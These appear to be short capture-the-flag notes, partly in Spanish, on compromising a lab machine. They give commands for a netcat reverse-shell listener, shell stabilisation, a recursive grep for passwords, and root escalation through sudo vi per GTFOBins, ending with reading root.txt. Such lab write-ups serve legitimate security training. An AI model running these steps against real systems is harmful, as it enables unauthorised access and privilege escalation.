nc -nlvp 1337
in the other window s shell generator

python3 -c 'import pty; pty.spawn("/bin/sh");'
stty raw echo; fg
export TERM=xterm

grep -i -R "pass"  ##se encotnro una password


sudo -l #metemos la password encontrada
#se observa que se puede ejecutar el comando vi
GTFOBins encotnramos como podemos ejecutar el comando vi como root
#https://gtfobins.github.io/gtfobins/vi/

sudo  /bin/vi /etc/postgresql/11/main/pg_hba.conf # <-- whoami , cat /rot/root.txt






